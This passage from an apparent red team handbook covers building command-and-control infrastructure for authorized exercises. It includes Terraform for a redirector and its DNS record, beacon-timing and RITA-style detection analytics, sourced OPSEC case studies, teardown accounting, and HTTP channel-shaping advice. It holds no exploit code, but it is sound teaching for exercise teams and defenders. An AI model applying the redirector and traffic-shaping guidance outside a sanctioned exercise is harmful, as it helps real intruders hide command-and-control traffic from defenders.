### A complete redirector module: VPS plus DNS

The following configuration provisions one Linux
redirector on DigitalOcean and its DNS record on
Cloudflare.
It is complete as written: provider requirements,
variables, the host, its firewall, the DNS record,
and outputs the inventory consumes.

```hcl
terraform {
  required_version = ">= 1.5"

  required_providers {
    digitalocean = {
      source  = "digitalocean/digitalocean"
      version = "~> 2.0"
    }
    cloudflare = {
      source  = "cloudflare/cloudflare"
      version = "~> 4.0"
    }
  }
}

variable "do_token" {
  description = "DigitalOcean API token for the infrastructure account"
  type        = string
  sensitive   = true
}

variable "cloudflare_api_token" {
  description = "Cloudflare API token scoped to the exercise zone"
  type        = string
  sensitive   = true
}

variable "zone_id" {
  description = "Cloudflare zone ID of the exercise domain"
  type        = string
}

variable "channel_host" {
  description = "Channel host name within the exercise zone"
  type        = string
  default     = "channel"
}

variable "region" {
  description = "DigitalOcean region for the redirector"
  type        = string
  default     = "fra1"
}

variable "operator_ssh_key_fingerprint" {
  description = "Fingerprint of the named operator SSH key registered with the provider"
  type        = string
}

provider "digitalocean" {
  token = var.do_token
}

provider "cloudflare" {
  api_token = var.cloudflare_api_token
}

resource "digitalocean_droplet" "redirector" {
  name     = "exercise-redirector-01"
  region   = var.region
  size     = "s-1vcpu-1gb"
  image    = "ubuntu-24-04-x64"
  ssh_keys = [var.operator_ssh_key_fingerprint]

  tags = ["exercise", "redirector"]
}

resource "digitalocean_firewall" "redirector" {
  name        = "exercise-redirector-fw"
  droplet_ids = [digitalocean_droplet.redirector.id]

  inbound_rule {
    protocol         = "tcp"
    port_range       = "443"
    source_addresses = ["0.0.0.0/0", "::/0"]
  }

  inbound_rule {
    protocol         = "tcp"
    port_range       = "80"
    source_addresses = ["0.0.0.0/0", "::/0"]
  }

  inbound_rule {
    protocol         = "tcp"
    port_range       = "22"
    source_addresses = ["203.0.113.0/28"]
  }

  outbound_rule {
    protocol              = "tcp"
    port_range            = "1-65535"
    destination_addresses = ["0.0.0.0/0", "::/0"]
  }

  outbound_rule {
    protocol              = "udp"
    port_range            = "53"
    destination_addresses = ["0.0.0.0/0", "::/0"]
  }
}

resource "cloudflare_record" "channel" {
  zone_id = var.zone_id
  name    = var.channel_host
  type    = "A"
  value   = digitalocean_droplet.redirector.ipv4_address
  ttl     = 300
  proxied = false
}

output "redirector_ipv4" {
  description = "Public IPv4 address of the redirector"
  value       = digitalocean_droplet.redirector.ipv4_address
}

output "channel_fqdn" {
  description = "Fully qualified channel host name"
  value       = cloudflare_record.channel.hostname
}
```

Reading the configuration as a reviewer:

- Port 443 and 80 are world-facing because the
  channel and certificate issuance require them;
  port 22 is restricted to the operator range —
  the single most important line in the firewall.
- The DNS record is unproxied (`proxied = false`),
  so the redirector is the public face directly;
  the CDN-fronted variant flips this decision and
  accepts the CDN consequences analysed earlier.
- Tags and names carry the exercise identity, so
  provider consoles and bills reconcile with the
  inventory without detective work.
- Tokens arrive as sensitive variables from the
  operation's secret handling, never as literals
  in the configuration; the configuration file
  itself is safe to file in the build record, and
  the variables file is not.

### Configuration of the host itself

Provisioning creates an empty host.
The redirector's software configuration arrives by
one of three documented routes:

- Cloud-init or user-data at first boot: a script
  or cloud-config the provider runs once.
  Suitable for installing the web server and
  placing the configuration the earlier deep
  dives wrote.
- A configuration-management run after boot —
  Ansible is the common documented choice in red
  team automation — applying roles for hardening,
  the web server, logging, and log shipping.
- An image built in advance with the software
  installed, leaving only per-exercise values to
  inject.

Whichever route is chosen, the rule is the same:
the running redirector's effective configuration
is reproducible from filed artefacts.
A hand-edit on the live host during the window is
a scope-visible change: it is logged, the filed
configuration is updated to match, or the change
is reverted.

A minimal cloud-init user-data for the droplet
above, installing nginx and enabling it, in the
documented cloud-config form:

```yaml
#cloud-config
package_update: true
packages:
  - nginx
  - unattended-upgrades
runcmd:
  - systemctl enable nginx
  - systemctl start nginx
```

The nginx server block itself is delivered from
the build record — the redirector configuration
of the nginx deep dive — rather than being
improvised inside user-data strings, so it can be
linted and reviewed as its own artefact.

### Multi-asset layouts

Real exercises provision a small fleet, and the
code should mirror the diagram:

- One module instance per redirector, parameterized
  by its profile and domain, so per-group
  redirectors are identical except in recorded
  values.
- The team server in its own configuration with
  stricter network rules — no public inbound
  except through its redirectors and the operator
  path — and never in the same apply as the
  disposable fronts if their lifecycles differ.
- Log shipping configured in code on every asset,
  pointing at the sink, so "the asset that forgot
  to log" cannot be created by this code at all.

### The limits of destroy, stated exactly

`terraform destroy` removes resources Terraform
manages, in the state it holds.
It does not:

- Delete data the assets created elsewhere:
  objects written to storage, messages in queues,
  DNS history at the registrar, certificates in
  transparency logs.
- Remove assets created by hand outside the
  configuration.
- Close provider accounts, release domains held
  at a registrar outside the configuration, or
  revoke credentials the assets used.
- Prove anything by itself: teardown evidence is
  the post-destroy verification — provider console
  checks, external DNS and port checks — filed
  against the inventory, with the destroy output
  as one input among them.

The teardown deep dive builds the full accounting
on exactly this distinction.

### Automation beyond provisioning

- Scheduled configuration verification: a periodic
  job that re-runs `plan` against the live estate
  and reports drift — an asset changed by hand, or
  changed by someone else, appears as a diff the
  operators must explain.
- Inventory generation from outputs: the apply
  step writes the inventory lines — identifiers,
  addresses, names — mechanically, removing the
  transcription errors that manual inventories
  breed.
- Guardrails in code review: provider tokens
  scoped per exercise, plans approved by a second
  named operator for anything touching the team
  server, and the saved-plan workflow above so
  what was reviewed is what runs.

### Infrastructure as code: build checklist

- [ ] Configuration filed in the build record;
      variables and state handled as credentials.
- [ ] Saved-plan workflow used; plan reviewed by
      a second operator before apply.
- [ ] Management access restricted in code, not
      by after-the-fact console edits.
- [ ] Host configuration delivered from filed
      artefacts; live hand-edits reconciled or
      reverted.
- [ ] Inventory generated or checked from outputs
      at apply time.
- [ ] Destroy rehearsed against the lab build
      before the exercise build exists.

## Deep dive: Detection surface — beacon timing analytics

Detection deserves the same depth as construction,
because the exercise exists to produce it.
This deep dive and the next give defenders the
analytical machinery in full, and give operators the
honest statement of what their parameters imply.
Nothing here is a secret kept from either side: the
ground-truth model means the operator hands over the
parameters and the defender shows what the parameters
reveal.

### Why timing survives shaping

A beacon must return.
Whatever its content, destination, or fingerprint,
its existence is a sequence of connection times from
one host, and sequences have statistics that content
inspection cannot add or remove.
The defender's dataset is the sequence of intervals
between a host's connections to a destination — or,
at coarser grain, between its egress events at all.

### The statistics, from first principles

Given a set of observed intervals, the elementary
descriptors are:

- The mean interval, which estimates the sleep
  parameter under any symmetric jitter model.
- The variance and standard deviation, which
  estimate the jitter's width.
- The coefficient of variation — standard
  deviation divided by mean — which normalizes
  spread so channels of different speeds compare.
- The minimum and maximum, which under a uniform
  jitter model estimate the hard bounds
  sleep x (1 - jitter) and sleep x (1 + jitter)
  directly.

Worked recovery, continuing the earlier example.
Observed intervals from a 60-second, 25-percent
uniform beacon cluster between 45 and 75 seconds
with mean near 60.
From the bounds alone: sleep is estimated as
(min + max) / 2 = 60, and jitter as
(max - min) / (max + min) = 30 / 120 = 25 percent.
The defender has recovered the operator's two
profile numbers from passive observation, with no
content access at all.
Sample size governs precision: bounds estimates
sharpen as the extremes are approached, so long
windows are the defender's friend and the reason
serious timing analytics run over days, not hours.

### Periodicity detection

Beyond interval statistics, spectral methods find
cycles directly:

- Autocorrelation of the connection-time series
  peaks at lags equal to the period and its
  multiples; a beacon's peak stands out against
  the decaying correlation of human-driven
  traffic.
- Fourier analysis of the binned event series
  concentrates a beacon's energy at its base
  frequency and harmonics; jitter spreads the
  energy but, being bounded, leaves a
  characteristic skirt around the peak.
- Inter-arrival histograms, as above, expose the
  bounded-uniform shape that timers produce and
  workloads almost never do.

Practical constraints defenders must state in
their own findings:

- Missing data — sensor gaps, host sleep, network
  outages — censor intervals and bias estimates;
  the analysis must record its observation
  windows honestly.
- Aggregating multiple destinations per host
  mixes channels; per-destination analysis is
  cleaner and per-host analysis is broader, and
  a competent hunt runs both.
- Legitimate timers exist: update checks,
  telemetry, keepalives.
  Timing alone indicts a timer, not a channel;
  the join with destination rarity, fingerprint,
  and process context is what makes a finding.

### Long connections and byte patterns

Timing analytics extend past polling:

- Connection duration: interactive sessions and
  long polling create durations that per-host
  baselines expose.
- Byte-count regularity: check-ins of near-equal
  size at near-regular times are a two-feature
  beacon; result uploads break size regularity
  exactly when tasking happened, which is its
  own timeline.
- Ratio patterns: a steady small-out, small-in
  rhythm differs measurably from the asymmetric
  bulk of downloads and the burstiness of
  browsing.

## Deep dive: RITA-style analysis

RITA — Real Intelligence Threat Analytics — is an
open-source framework for hunting C2 in network
metadata, developed by Active Countermeasures and
widely used as the reference design for this class
of analysis.
Its published methodology is summarized here
because it organizes the detection surface better
than any single technique, and because exercise
defenders frequently run RITA itself or tools
modelled on it.

### Inputs and orientation

RITA ingests connection metadata — in its
documented deployments, Zeek connection logs and
related files — and analyses it per dataset over
time windows, typically a day per analysis.
Its orientation is hunting, not alerting on known
indicators: it scores patterns that C2 produces,
across all destinations, so that unknown channels
surface for analyst review.

### Beacon scoring

RITA's beacon analysis examines each source-to-
destination pair's connection timing and assigns
a score between 0 and 1 expressing how
beacon-like the pattern is.
Its published approach combines properties of
the interval distribution, including:

- Consistency of intervals around a central
  period — low dispersion scores higher.
- The distribution's shape, assessed with
  measures that include skewness and kurtosis
  concepts, rewarding the tight, symmetric shapes
  timers produce.
- The proportion of the window the pattern covers
  and the number of connections supporting it —
  a perfect rhythm seen four times is weaker
  evidence than a strong rhythm seen four hundred
  times.

The operator's translation is direct: the sleep
and jitter in the profile set the ceiling on this
score, and the ground-truth pack lets the client
verify that its deployment of the analysis
actually scores the exercise channel as designed.
A channel that scores low because the sensor saw
only a fraction of its connections is a logging
gap finding, and RITA-style output separates that
case — too few observations — from a genuinely
irregular channel.

### DNS analytics in RITA

RITA's DNS module applies the arithmetic of this
skill's DNS deep dive at fleet scale:

- It examines subdomain volume and length per
  registered domain, surfacing domains whose
  subdomains carry data-sized payloads.
- Hosts querying one parent domain with many
  unique, long subdomains rise to the top of the
  review list — the unique-name strategy made
  visible.
- The analysis runs on resolver or DNS log data
  the environment already collects, which is why
  the DNS channel's ground truth specifies which
  resolver logs the exercise expects to be used.

### Long connections and data-volume analysis

Two further RITA analyses complete the set:

- Long-connection analysis ranks connections and
  host pairs by total connection duration,
  surfacing the interactive sessions, long polls,
  and tunnels that duration baselines expose.
- Data-volume analysis examines bytes transferred
  per pair, surfacing exfiltration-shaped totals
  and the steady accumulation of a patient
  channel alike.

### Using RITA-style output in an exercise report

- Report the exercise channel's scores as
  measured, with the analysis window and the
  observation completeness stated.
- Separate "the analysis scored us and nobody
  reviewed it" — an alert-handling gap — from
  "the analysis could not score us" — a
  visibility or logic gap.
  The fixes differ entirely, and the report that
  blurs them wastes the exercise.
- Retest after tuning with the same dataset
  shape: same window length, same hosts, same
  channel parameters, so the before and after
  scores are comparable.

### Timing and RITA: defender checklist

- [ ] Connection metadata retained long enough
      for multi-day windows; beacon hunting on
      one hour of data is theatre.
- [ ] Per-destination and per-host analyses both
      run; aggregation choices documented.
- [ ] Legitimate timer baselines — updaters,
      telemetry — catalogued so findings join
      timing with context.
- [ ] Exercise ground truth used to validate the
      pipeline end to end at least once per
      engagement cycle.

## Deep dive: Detection surface — TLS, DNS, and transparency

The previous deep dive covered time.
This one covers identity: what the handshake, the
name system, and the public certificate record say
about a channel, and how redirectors themselves are
found.

### JA3 and JA4 matching in practice

Fingerprint detection works in three modes, and a
competent programme uses all three distinctly:

Known-bad matching.
Published fingerprint lists associate specific JA3
values with specific malware families and
framework defaults.
Strength: precise when the association is current.
Weakness: fingerprints identify TLS stacks, and a
stack is shared, versioned, and configurable — the
same value can belong to a legitimate library user,
and the malicious user can move stacks.
Reports must state the association's source and
date, not treat a list entry as a verdict.

Rarity analysis.
Within one environment, the distribution of JA3
and JA4 values is dominated by a small set — the
fleet's browsers, operating-system services, and
sanctioned applications.
A value outside that set, especially from a process
outside the sanctioned set, is a hunting lead
proportional to its rarity.
This mode needs no threat intelligence at all; it
needs a baseline, which is why the TLS deep dive
has operators measure against the same baseline.

Pair and context analysis.
JA3 with JA3S, fingerprint with destination,
fingerprint with process: the joins are where
precision lives.
A browser's fingerprint connecting to a rare
domain is one picture; an unsigned binary's rare
fingerprint connecting to the same domain is the
finding.

ECH's spread changes the balance over time: as
SNI visibility declines, fingerprint and
destination metadata carry more of the load, and
sensor programmes should say so in their roadmaps
rather than discovering it in an exercise.

### DNS analytics beyond RITA

The DNS deep dive gave the substrate arithmetic;
defenders operationalize it as a standing analytic
set:

- Newly registered domain lookups, joined with
  first-seen-in-environment data: a domain can be
  old to the world and new to this fleet, and the
  second fact is locally computable without any
  external feed.
- Domain generation algorithm detection:
  character-distribution and Markov-style models
  that score names for machine-generatedness,
  tuned on the environment's own legitimate names
  to control false positives from content-delivery
  and security-product domains that are also
  machine-generated.
- Query-type baselines per host class: TXT, NULL,
  and other rare types from workstations are
  near-zero-baseline events in most environments.
- NXDOMAIN and failure analytics: sustained
  failure rates indicate scanning, mistyping, or
  a channel whose encoding or delegation broke —
  all three are findings.
- Passive DNS: the historical record of which
  names resolved to which addresses, which turns
  a single burned domain into a map of its
  sibling infrastructure when addresses were
  shared — the reason infrastructure separation
  is an OPSEC rule and not a preference.

Protective DNS services productize much of this;
the exercise question is whether the client's
deployment actually sees the in-scope hosts'
queries — split-horizon designs, DoH bypass, and
hard-coded resolvers all create the blind spots
the channel chapters described, and the ground
truth must state which hosts' DNS the defence
genuinely observes.

### Certificate-transparency monitoring

Transparency logs turn issuance into an early
warning system:

- Monitoring for the organization's own names
  catches unauthorized certificates — a
  supply-chain and impersonation control that
  exists independently of red teaming.
- Monitoring for exercise domains, by the
  exercise's own defenders, tests whether the
  client's programme would catch new
  infrastructure stood up against it: the first
  certificate for the channel domain is a
  timestamped public event, and time-to-detect
  can be measured from issuance, not from first
  traffic.
- Clustering by issuance patterns — same
  authority, same hour, similar names — maps
  infrastructure batches in adversary research;
  exercise operators should expect their domains
  to be correlatable in exactly this way when
  they are provisioned in a batch, and the design
  review decides whether that correlation is
  acceptable realism or an avoidable tell.

### Redirector detection

Redirectors are infrastructure, and infrastructure
is enumerable:

- Internet-wide scanning continuously indexes
  listening services, their banners, their
  certificates, and their response behaviours.
  A redirector's public face is in those datasets
  within days of exposure, whether or not the
  target environment ever touches it.
- Response-fingerprinting distinguishes stacks and
  configurations: default error pages, header
  order and casing, and behaviour on malformed
  requests all narrow what a host is running.
  The separation tests in the redirector chapters
  are, read from the other side, the defender's
  enumeration checklist.
- A host that serves a thin decoy on most paths
  and behaves differently — different timing,
  different headers, different errors — on one
  path family has announced where its profile
  lives.
  Defenders probe for exactly this asymmetry;
  operators measure it in the lab and record
  what they could not remove.
- Certificate and DNS joins connect the
  redirector to its domain batch and, where
  separation failed, toward the team server.
  Every historical case of an operation's
  infrastructure being mapped by researchers
  runs through these joins.

The honest summary for operators: a redirector
hides the team server from the target's casual
view and from direct attack.
It does not make the infrastructure invisible to
a motivated analyst with scan data, and exercise
designs that assume otherwise produce findings
about the design's assumptions, written by the
defenders, in the report.

### Endpoint joins: where most findings close

Network analytics nominate; endpoint telemetry
confirms:

- The process that owns the connection, its
  signature state, its path, and its parentage.
- Whether that process has any sanctioned reason
  to speak to that destination class at all.
- The artefacts the agent leaves by existing:
  files, services, scheduled tasks, pipe names,
  memory patterns — each framework chapter's
  defender notes name its family's specifics.
- The join key discipline: host, process, and
  time, in one time standard, across network and
  endpoint records.
  Most "we saw it but could not confirm it"
  findings are join failures, and they are fixed
  with data engineering, not with more analytics.

## Deep dive: Documented OPSEC failure case studies

Case studies are included only where the public
record — vendor investigations, provider
disclosures, and court or government publications
— supports the account.
Each study states what failed, what the record
shows, and the rule the exercise programme takes
from it.
Where the record is contested, the study says so
rather than choosing a side for narrative neatness.

### Case study: SUNBURST and the DNS channel

In December 2020, FireEye — now part of Google
Cloud's Mandiant — disclosed a supply-chain
compromise of SolarWinds' Orion platform, and
Microsoft and other investigators published
detailed analyses of the implanted component,
called SUNBURST.

What the published record shows about its C2:

- The implant used DNS as its channel: it encoded
  a victim identifier into subdomains of a
  domain the operators controlled, and read
  tasking from the responses, with the resolver
  path carrying the traffic.
- It waited — analyses describe a dormancy of
  roughly twelve to fourteen days after
  installation before beginning its network
  behaviour — and it checked its environment
  extensively before and during operation.
- The encoded subdomains were long and
  high-entropy, and the domain's registration
  and behaviour became central evidence once
  investigators began from the FireEye
  disclosure.

Lessons the exercise programme takes:

- DNS channels are real tradecraft at the
  highest level of resourcing, and their
  detection is a resolver-logging discipline —
  the campaign was unravelled from network and
  endpoint evidence once a detection started
  the inquiry, not prevented by the channel's
  subtlety.
- Dormancy and environment checks are behaviour
  parameters like sleep and jitter: they belong
  in design records, because defenders model
  them and because an exercise agent that
  behaves unlike its documentation invalidates
  the findings built on it.
- Supply-chain placement — the implant arriving
  inside a trusted update — is the part of the
  case no exercise may imitate: exercises place
  agents by the owner's own hand on named
  systems, and the case is taught for its
  channel and detection lessons, not its access
  method.

### Case study: Platform action against fronting

The 2018 platform changes in the domain-fronting
deep dive are also an OPSEC case study, from the
other side: every operator — privacy tool,
publisher, or intelligence service — that had
built on the SNI-to-Host mismatch held
infrastructure whose core property a third party
could revoke unilaterally, and did.

The record is public on all sides: Google's and
Amazon's changes were reported contemporaneously,
and the developers of tools that depended on
fronting wrote publicly about the breakage and
their migrations.

The rule: a channel property that exists by a
third party's tolerance is a dependency with no
contract.
Design reviews list such properties explicitly
and price their revocation into the design —
which for fronting, after 2018, means not
building on it at all.

### Case study: Team-server exposure and enumeration

Over several years, multiple security firms and
independent researchers have published work
enumerating exposed Cobalt Strike team servers
across the internet — identifying them from
network artefacts, clustering them, and in some
cases attributing them to campaigns.
Google Cloud's security team published detection
and hunting material for Cobalt Strike in 2022,
including signatures aimed at its components,
explicitly to raise the cost of its misuse.

What the record shows:

- The enumeration targets were servers reachable
  by the researchers — that is, servers whose
  operators had left management or listener
  surfaces exposed to the internet without the
  separation this skill mandates.
- Artefact-based clustering worked because
  defaults and common configurations repeat:
  the same certificates, the same response
  behaviours, the same profile shapes.

The rule is the team-server chapter's rule,
arrived at from the public evidence: exposure
plus defaults equals attribution.
An exercise server that is unexposed and
individually configured gives enumeration
nothing to cluster, and the review verifies
both properties rather than asserting them.

### Case study: Registrar and infrastructure action

A further documented pattern is platform-side
remediation against adversary infrastructure:
Microsoft has publicly described, over a series
of actions since 2016, obtaining court orders
to seize or sinkhole domains used by the actor
it calls Strontium — also known as APT28 or
Fancy Bear — and similar provider and registrar
actions have been documented against other
actors' C2 domains.

What the record shows for operators:

- Domains are held at the pleasure of
  registrars, registries, and courts, under
  abuse processes that do not consult the
  registrant's schedule.
- An operation — authorized or not — that
  cannot tolerate losing its domain mid-window
  has a single point of failure it chose.

For an authorized exercise the same machinery
is protective rather than threatening: the
owner's own domains are registered truthfully
and can be defended against false reports with
documentation — one more reason the scope
record names the infrastructure owner and the
domains are registered to them.

### What was deliberately omitted

Popular retellings attach dramatic OPSEC
failures to named operations on evidence that
would not survive the sourcing standard of this
skill — single-source claims, intelligence
reporting without published methodology, and
stories that improve with each telling.
They are omitted here on purpose.
An exercise programme that teaches from
unsourced stories trains its operators to
believe narratives; one that teaches from the
published record trains them to read evidence,
which is the skill the rest of this book is
trying to build.

## Deep dive: Lifecycle, burn and rotation, teardown accounting

Infrastructure has a life: designed, built,
operated, burned or retired, and accounted for.
This final deep dive governs the transitions,
because most real-world harm from exercise
infrastructure comes not from its operation but
from its afterlife — assets forgotten, credentials
unrevoked, domains lapsing into other hands.

### Lifecycle stages and their gates

| Stage | Entry gate | Exit evidence |
|---|---|---|
| Designed | Scope record signed | Diagram and classification approved |
| Built | Plan reviewed | Inventory matches build; separation tests passed |
| Lab-proven | Build complete | Profile, failure paths, and stop tested on replicas |
| Live | Window opens | Daily reconciliation running |
| Degraded | Failure or partial block recorded | Decision logged: continue, repair with approval, or close |
| Burned | Burn decision taken | Rotation or closure executed and recorded |
| Retired | Window ends or burn closes the asset | Teardown verification per asset |
| Accounted | Teardown verified | Inventory closed line by line; report filed |

No stage is skipped in the record even when it is
skipped in time: a build that goes live the day it
is built still gets its lab-proven line, stating
what was tested and what was waived by whom.

### Burn: definitions before decisions

An asset is burned for a stated audience:

- Burned to the exercise's defenders: they have
  identified it and can act on it.
  Inside the exercise model this is a result —
  often the result the exercise was bought to
  produce.
- Burned to third parties: blocklists, feeds,
  categorization services, or researchers have
  associated it with the operation.
  The asset's realism is spent even if the
  exercise continues.
- Burned by compromise: an unauthorized party
  has interacted with the asset beyond passive
  probing — attempted exploitation of the
  redirector, credential attacks on operator
  access, or contact with an agent.
  This is a security incident inside the
  exercise, handled by the stop conditions and
  the owner's incident process, not by rotation.

Decisions differ per audience, which is why the
single word "burned" is banned from decision
records unless its audience is attached.

### Rotation decision-making

Rotation — replacing a burned or aging asset
with a fresh one mid-operation — is a scope
decision with a paper trail:

Questions the decision record answers:

- What evidence says the asset is burned, and to
  whom?
- What does rotation cost the exercise's
  measurement?
  Rotating away from the client's own detection
  destroys the finding's follow-through: the
  block, the hunt, and the response are the
  exercise's product, and a rotation that
  outruns them must be justified against the
  exercise purpose, not just the operator's
  comfort.
- Is the replacement inside the approved design —
  same channel, same classification, named in
  the inventory before it carries traffic?
- Who approved, and were the defenders' agreed
  notifications honoured under the exercise
  model?

Defaults that follow from the workflow:

- A block by the exercise's defenders is
  recorded, not rotated around, unless the
  rules of engagement written before the window
  say otherwise.
- Third-party burning of a decoy or redirector
  may justify rotation where the exercise's
  remaining value depends on a working channel
  and the scope pre-approves the pattern.
- Compromise never justifies quiet rotation; it
  triggers the incident path.

### Aging and pre-planned retirement

Not every retirement is a burn.
Assets also retire because:

- The window ends — the normal case, planned
  from the start.
- A certificate, domain registration, or provider
  term approaches expiry inside an extended
  window, and renewal would outlive the
  exercise's need.
- The design's assumptions expire: a provider
  changes terms, a platform changes behaviour —
  the fronting case study is the standing
  example — and the asset's foundation is gone.

Pre-planned retirement dates are set at build
time per asset and appear in the inventory, so
teardown is the execution of a plan, not an
improvisation under time pressure at the
exercise's tired end.

### Teardown accounting, line by line

The teardown owner closes every inventory line
with a verification method, not a checkbox
mentality:

| Asset class | Closure action | Verification |
|---|---|---|
| Agents | Stop tasked; agent removed | Owner confirms removal on each named target; silence observed for one full sleep cycle beyond the last expected check-in |
| Team server | Service stopped; host destroyed or returned | Provider record shows destruction; management port unreachable |
| Redirectors | Service stopped; host destroyed | External scan shows no listener; DNS removed |
| Domains | Records removed; domain released, transferred to the owner, or parked per record | External resolver returns no exercise records; registrar state matches the recorded decision |
| Certificates | Keys destroyed with hosts; certificates left to expire or revoked where the authority supports it | Transparency record acknowledged as permanent history — it cannot be deleted, and the report says so |
| Cloud resources | Queues, buckets, functions, roles deleted | Console and API listing empty; versioned objects addressed explicitly |
| Credentials | Operator accounts, API tokens, SaaS tokens revoked by name | Provider audit shows revocation; a test use fails |
| Logs | Archived to the agreed location; working copies deleted | Archive checksum recorded; spot-check retrieval succeeds |
| Code and state | Terraform state and build artefacts archived or destroyed per record | Repository and storage locations listed in the closure note |

Two accounting subtleties decide whether closure
is real:

- Silence verification needs time.
  An agent with a seven-day sleep cannot be
  declared silent one hour after the stop.
  The closure schedule is derived from the
  longest configured interval in the operation,
  and interim closure states are reported as
  interim.
- Public history does not close.
  Transparency logs, passive DNS, and scan
  datasets retain the infrastructure's record
  permanently.
  Teardown ends the operation's control and
  exposure; it does not erase the past, and
  reports that claim erasure are corrected.

### Residual-risk statement

Every closure produces a short residual-risk
statement:

- What remains in the world: public records,
  retained logs, archived evidence, parked
  domains.
- Who holds it and under what retention.
- What would trigger revisiting the closure:
  a parked domain approaching release, an
  archive reaching its retention end, a
  credential whose revocation could not be
  verified and is therefore monitored.

The statement is the last page of the operation's
record and the first page a future reviewer
reads.

### Lifecycle: build checklist

- [ ] Retirement date or condition recorded per
      asset at build time.
- [ ] Burn audiences defined; decision template
      filed before the window.
- [ ] Rotation pre-approvals, if any, written
      into the rules of engagement — none
      invented mid-window.
- [ ] Teardown verification methods chosen per
      asset class, with silence windows derived
      from real sleep parameters.
- [ ] Residual-risk statement drafted at build
      time and completed at closure.

## Deep dive: HTTP channel mechanics in depth

The HTTPS polling chapter treated the channel as a
loop.
This chapter treats it as HTTP: the protocol details
that decide what the profile can express, what the
proxy sees, and where the channel's artefacts hide.

### Request anatomy as a channel budget

An HTTP request offers a fixed set of carriers:

| Carrier | Carries | Observed by | Practical character |
|---|---|---|---|
| Method | A few bits — which verb | Every log | GET and POST dominate real traffic; exotic verbs are events |
| URI path | Tens of characters comfortably | Proxy and server logs | Paths are indexed, searched, and baselined per destination |
| Query string | Tens to hundreds of characters | Proxy and server logs | High-entropy values here are a classic analytic target |
| Headers | Names and values, order included | Inspecting proxies; servers | The richest carrier and the richest fingerprint |
| Cookies | Name-value pairs set by the server, returned by the client | Inspecting proxies; servers | Stateful by design; sizes are watched by some proxies |
| Body | Arbitrary, method permitting | Inspecting proxies; servers | GET bodies are anomalous; POST bodies are ordinary |

A profile distributes its three payloads —
metadata, identifier, output — across these
carriers, as the Malleable C2 chapter showed in
language form.
The distribution is a detection decision: each
carrier has a different baseline, a different log
fidelity, and a different analytic already waiting
for abuse of it.

### Header order, casing, and completeness

HTTP/1.1 header names are case-insensitive, and
real clients send them in characteristic orders
with characteristic companions.
An inspecting proxy or a passive HTTP fingerprinter
— the JA4 family's HTTP member exists for this
reason — sees:

- Which headers are present at all.
  A request with no `Accept-Language`, no
  `Accept-Encoding`, and a single custom header
  does not resemble the browser its User-Agent
  names, whatever the string says.
- The order and casing, which libraries fix by
  their implementation and browsers by theirs.
- The values' internal consistency: encodings the
  client claims to accept, languages matching the
  claimed platform, connection behaviours matching
  the claimed stack.

Profile discipline follows: the header set is
built as a set, reviewed against a capture of the
real client class being resembled, and measured
with the same tools defenders use — the
no-gimmick rule applied to headers.
A profile that copies only the User-Agent string
has shaped one field of dozens.

### Cookies as channel state

Cookies give an HTTP channel server-assigned
state:

- The server sets a value in a response; the agent
  returns it on later requests without designing
  an identifier scheme of its own.
- That convenience is also a record: cookie names
  and value shapes per destination are baselined
  by inspecting proxies, and a cookie whose value
  rotates through high-entropy strings on a fixed
  name is a structured signal with a label on it.
- Cookie attributes — path, expiry, flags — are
  part of the resemblance.
  A session cookie that never expires, on a
  service whose real cookies live for hours, is a
  small contradiction a thorough analyst will
  find.

Frameworks that carry metadata in cookies, as the
example profile did, inherit all of this; the
ground-truth pack records the cookie names and
the transform that produces their values.

### Caching: the channel's silent third party

HTTP caching can store, reuse, and expose channel
traffic:

- Intermediary caches between agent and redirector
  may serve a cached tasking response to a later
  check-in, delivering stale tasking or none.
- Responses carrying results must never be cached;
  a cache that stores them holds exercise data
  outside the operation's control.
- The profile therefore sets cache behaviour
  explicitly on channel paths — the documented
  response headers `Cache-Control: no-store` is
  the strong form — and the redirector
  configuration verifies it, because a CDN-fronted
  design multiplies the caching parties.
- Cache-related headers also fingerprint: a
  channel that sends none, on paths where the
  resembled class always sends some, differs in
  the negative space.

Lab test: run the channel through the target
environment's actual proxy in the lab segment and
diff the request the team server receives against
the request the agent sent.
Every header added, removed, or reordered by the
path is a fact the profile must accommodate and
the ground truth must record.

### Content types and bodies

- The declared `Content-Type` and the body's
  actual structure must agree, and both must
  agree with the endpoint's claimed purpose.
  JSON paths return JSON-shaped bodies; form
  posts carry form-shaped bodies.
- Inspecting proxies and data-loss tools parse
  bodies by declared type; a mismatch is both a
  detection feature and a reliability hazard,
  because a parser that fails may block what a
  parser that succeeds would pass.
- Compression is a client claim and a body fact:
  advertising `gzip` in `Accept-Encoding` and
  never accepting a compressed response is
  ordinary; sending compressed bodies where the
  class never does is a feature.
  Record which the profile does.

### HTTP/2 and HTTP/3 channels

Modern transports change the wire, not the
reasoning:

HTTP/2, defined in RFC 9113:

- Multiplexes streams over one connection, so a
  channel's requests may share a connection with
  each other and appear as stream events rather
  than connection events.
- Compresses headers with HPACK, which changes
  what passive observers can extract without
  terminating the connection.
- Has its own fingerprinting surface — settings
  frames, window sizes, stream priorities — which
  the JA4 family and research tooling cover.
  An agent whose HTTP/2 behaviour comes from a
  library no legitimate application on the host
  uses is rare in a new dimension.

HTTP/3, defined in RFC 9114, runs over QUIC on
UDP:

- The connection is encrypted by QUIC's TLS 1.3
  integration from the first packet, reducing
  passive metadata to timing, sizes, and
  addresses.
- Many enterprise egress policies still handle
  UDP/443 conservatively — blocking it and
  forcing fallback to TCP-based HTTP — so an
  HTTP/3 channel design must document the
  environment's actual QUIC posture from lab
  testing.
- Connection migration, a QUIC feature, lets a
  connection survive address changes; for a
  fixed exercise agent it adds complexity
  without exercise value, and designs should
  say whether it is in play.

Framework support for these transports varies by
version; the design record names the transport
version actually negotiated in the lab capture,
not the one the marketing page lists.

### HTTP mechanics: build checklist

- [ ] Carrier distribution for metadata,
      identifier, and output chosen and recorded
      per carrier baseline.
- [ ] Header set reviewed as a set against a
      real capture of the resembled class.
- [ ] Cookie names, attributes, and value
      transforms recorded for ground truth.
- [ ] Cache behaviour set explicitly and
      verified through the real proxy path.
- [ ] Content types and body structures mutually
      consistent and consistent with the paths'
      claimed purpose.
- [ ] Negotiated HTTP version captured in the
      lab and recorded.

## Deep dive: Listener engineering and staging

A listener is where the channel terminates on the
operator's side.
Its engineering decides what the internet can do
to the operation, what the agent can be given, and
what the first seconds of an agent's life look
like in the logs.

### Listener placement patterns

| Pattern | Where the listener lives | Consequence |
|---|---|---|
| On the team server, reached through redirectors | Server terminates; redirectors forward | One termination point; redirector rules are the gate |
| On the redirector itself | Front host terminates, relays results inward | Team server never speaks the channel protocol; relay becomes a component to inventory |
| On a dedicated front service | A cloud or SaaS endpoint terminates | Provider logs and limits enter the design |
